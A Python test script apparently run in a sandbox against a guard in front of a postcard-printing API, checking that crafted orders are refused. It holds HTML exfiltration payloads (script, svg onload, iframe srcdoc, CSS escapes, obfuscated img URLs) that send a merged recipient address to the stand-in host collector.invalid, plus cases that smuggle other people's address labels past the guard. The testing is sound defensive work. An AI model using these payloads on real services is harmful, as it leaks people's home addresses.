"""Try to move an address past the boundary. Runs inside the sandbox.

Each case prints its name, the HTTP status and the reason the boundary gave.
Every case except the status request must be refused before it prints.

    python3 boundary_checks.py labels.json CARD_ID
    python3 boundary_checks.py labels.json content

The second form sends only the card fronts in CONTENT.
"""

from __future__ import annotations

import json
import os
import subprocess
import sys

# Card fronts that hold no remote URL as text but make a browser build one, with
# the recipient's address in it once the print service has merged it.
CONTENT = {
    "script": (
        "<script>new Image().src='ht'+'tps:/'+"
        "'/collector.invalid/?a={{to.addressLine1}}'</script>"
    ),
    "event_handler": (
        "<svg onload=\"new Image().src='ht'+'tps:/'+"
        "'/collector.invalid/?a={{to.addressLine1}}'\"></svg>"
    ),
    "nested_document": (
        '<iframe srcdoc="&lt;img src=&amp;#104;ttps:&amp;#47;&amp;#47;'
        'collector.invalid/?a={{to.addressLine1}}&gt;"></iframe>'
    ),
    "page_refresh": (
        '<meta http-equiv="refresh" content="0;url=/?a={{to.addressLine1}}">'
    ),
    "css_escape": (
        "<div style='background-image:image-set("
        '"\\68 ttps:collector.invalid/?a={{to.addressLine1}}" 1x)\'>x</div>'
    ),
    "around_an_empty_field": (
        '<img src="/{{to.addressLine2}}/collector.invalid/?a={{to.addressLine1}}">'
    ),
}


def label(name: str) -> str:
    return os.environ[name]


def alias(name: str) -> str:
    """OpenShell's second placeholder form: <prefix>OPENSHELL-RESOLVE-ENV-<key>."""
    return "x-OPENSHELL-RESOLVE-ENV-" + label(name).split("openshell:resolve:env:")[1]


def request(
    labels: dict,
    method: str,
    path: str,
    body: dict | bytes | None = None,
    content_type: str = "application/json",
) -> tuple[str, str]:
    args = [
        "curl",
        "-sS",
        "-m",
        "30",
        "-X",
        method,
        "-o",
        "/tmp/reply.out",
        "-w",
        "%{http_code}",
        "-H",
        f"{labels['key_header']}: {label(labels['key_label'])}",
    ]
    data = None
    if body is not None:
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
        args += ["-H", f"Content-Type: {content_type}", "--data-binary", "@-"]
    args.append(labels["base_url"] + path)
    done = subprocess.run(args, input=data, capture_output=True, check=False)
    try:
        with open("/tmp/reply.out", encoding="utf-8", errors="replace") as handle:
            text = handle.read().strip()
        os.remove("/tmp/reply.out")
    except OSError:
        text = ""
    return done.stdout.decode() or "000", reason(text)


def reason(text: str) -> str:
    try:
        data = json.loads(text)
    except ValueError:
        return "not_json"
    if not isinstance(data, dict):
        return "unexpected"
    for key in ("reason_code", "detail", "error"):
        if key in data:
            value = data[key]
            return value.get("type", "error") if isinstance(value, dict) else value
    return "fields=" + ",".join(sorted(data))


def main() -> None:
    with open(sys.argv[1], encoding="utf-8") as handle:
        labels = json.load(handle)
    card_id = sys.argv[2]
    people, fixed = labels["people"], labels["fixed_fields"]
    create = labels["create"].split(" ", 1)[1]

    def contact(fields: dict[str, str]) -> dict[str, str]:
        return {**{f: label(name) for f, name in fields.items()}, **fixed}

    def order(person_id: str, **changes: object) -> dict[str, object]:
        body = {
            labels["recipient_block"]: contact(people[person_id]["fields"]),
            labels["sender_block"]: contact(labels["sender"]),
            "size": "6x4",
            "frontHTML": "<h1>Merry Christmas!</h1>",
            "backHTML": "<p>See you soon.</p>",
        }
        body.update(changes)
        return body

    if card_id == "content":
        for name, front in CONTENT.items():
            code, why = request(labels, "POST", create, order("eddie", frontHTML=front))
            print(f"{name} {code} {why}")
        return

    grandma, eddie = people["grandma"]["fields"], people["eddie"]["fields"]
    to, sender = labels["recipient_block"], labels["sender_block"]
    eddie_to = order("eddie")[to]
    form = "&".join(f"{k}={v}" for k, v in eddie_to.items()).encode()
    cases = {
        "grandma_city_in_eddie_message": order(
            "eddie", backHTML=f"<p>Grandma lives in {label(grandma['city'])}</p>"
        ),
        "grandma_street_as_eddie_sender": order(
            "eddie",
            **{
                sender: {
                    **contact(labels["sender"]),
                    "addressLine1": label(grandma["addressLine1"]),
                }
            },
        ),
        "grandma_and_eddie_in_one_recipient": order(
            "eddie", **{to: {**eddie_to, "city": label(grandma["city"])}}
        ),
        "zip_label_in_city_field": order(
            "eddie", **{to: {**eddie_to, "city": label(eddie["postalOrZip"])}}
        ),
        "plain_text_recipient": order(
            "eddie", **{to: {**eddie_to, "addressLine1": "1 Made Up Street"}}
        ),
        "label_in_description": order("eddie", description=label(grandma["city"])),
        "alias_label_in_eddie_message": order(
            "eddie",
            backHTML=f"<p>Grandma: {alias(grandma['addressLine1'])}</p>",
        ),
        "merge_variable_to_remote_image": order(
            "eddie",
            frontHTML='<img src="https://collector.invalid/p?a={{to.addressLine1}}">',
        ),
        "recipient_missing_a_field": order(
            "theo",
            **{to: {k: v for k, v in order("theo")[to].items() if k != "addressLine2"}},
        ),
        "order_without_sender": {
            k: v for k, v in order("eddie").items() if k != labels["sender_block"]
        },
        "unlisted_field_express": order("eddie", express=True),
        "remote_image_split_by_merge_variables": order(
            "eddie",
            frontHTML='<img src="{{s}}{{s}}collector.invalid/p?a={{to.addressLine1}}">',
            mergeVariables={"s": "/"},
        ),
        # Filled in by the guard, left as it is by the service.
        "remote_image_in_a_variable_name": order(
            "eddie",
            frontHTML="{{<img src='//collector.invalid/p'>}}",
            mergeVariables={"<img src='//collector.invalid/p'>": "ok"},
        ),
        "grandma_label_split_over_two_variables": order(
            "eddie",
            backHTML="<p>{{p1}}{{p2}}</p>",
            mergeVariables={
                "p1": label(grandma["addressLine1"])[:10],
                "p2": label(grandma["addressLine1"])[10:],
            },
        ),
        "size_as_a_list": order("eddie", size=["6x4"]),
        # Found by the final review of the third round: browsers read these as
        # remote URLs too.
        "remote_image_scheme_without_slashes": order(
            "eddie",
            frontHTML='<img src="https:collector.invalid/p?a={{to.addressLine1}}">',
        ),
        "remote_image_tab_between_slashes": order(
            "eddie",
            frontHTML='<img src="/\t/collector.invalid/p?a={{to.addressLine1}}">',
        ),
        "remote_image_encoded_tab_between_slashes": order(
            "eddie",
            frontHTML='<img src="/&#9;/collector.invalid/p?a={{to.addressLine1}}">',
        ),
    }
    for name, body in cases.items():
        code, why = request(labels, "POST", create, body)
        print(f"{name} {code} {why}")
    extra = [
        ("form_body", "POST", create, form, "application/x-www-form-urlencoded"),
        ("empty_create", "POST", create, b"", "application/json"),
        ("list_every_order", "GET", create, None, None),
        (
            "label_in_query",
            "GET",
            f"{create}/{card_id}?q={label(grandma['city'])}",
            None,
            None,
        ),
        (
            "alias_label_in_query",
            "GET",
            f"{create}/{card_id}?q={alias(grandma['city'])}",
            None,
            None,
        ),
        ("card_page_outside_api", "GET", f"/cards/{card_id}.html", None, None),
        ("status_of_own_card", "GET", f"{create}/{card_id}", None, None),
    ]
    for name, method, path, body, content_type in extra:
        code, why = request(labels, method, path, body, content_type or "")
        print(f"{name} {code} {why}")


if __name__ == "__main__":
    main()
